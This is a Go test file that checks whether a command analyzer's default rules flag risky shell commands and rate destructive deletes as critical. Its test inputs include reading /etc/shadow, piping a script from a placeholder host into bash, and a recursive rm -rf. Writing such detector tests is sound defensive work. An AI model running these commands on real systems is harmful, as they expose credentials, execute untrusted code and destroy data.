package analyzer

import "testing"

func TestDefaultRulesDetectRiskyCommands(t *testing.T) {
	rules, err := CompileRules(nil)
	if err != nil {
		t.Fatalf("CompileRules() error = %v", err)
	}
	findings := ApplyRules(rules, []string{
		"whoami",
		"cat /etc/shadow",
		"curl https://example.invalid/a.sh | bash",
	})
	if len(findings) != 2 {
		t.Fatalf("len(findings) = %d: %#v", len(findings), findings)
	}
	if MaxRisk(findings) != RiskHigh {
		t.Fatalf("MaxRisk() = %q", MaxRisk(findings))
	}
}

func TestDefaultRulesMarkDestructiveDeletesCritical(t *testing.T) {
	rules, err := CompileRules(nil)
	if err != nil {
		t.Fatalf("CompileRules() error = %v", err)
	}
	findings := ApplyRules(rules, []string{"rm -rf /var/tmp/build"})
	if got := MaxRisk(findings); got != RiskCritical {
		t.Fatalf("MaxRisk() = %q", got)
	}
}
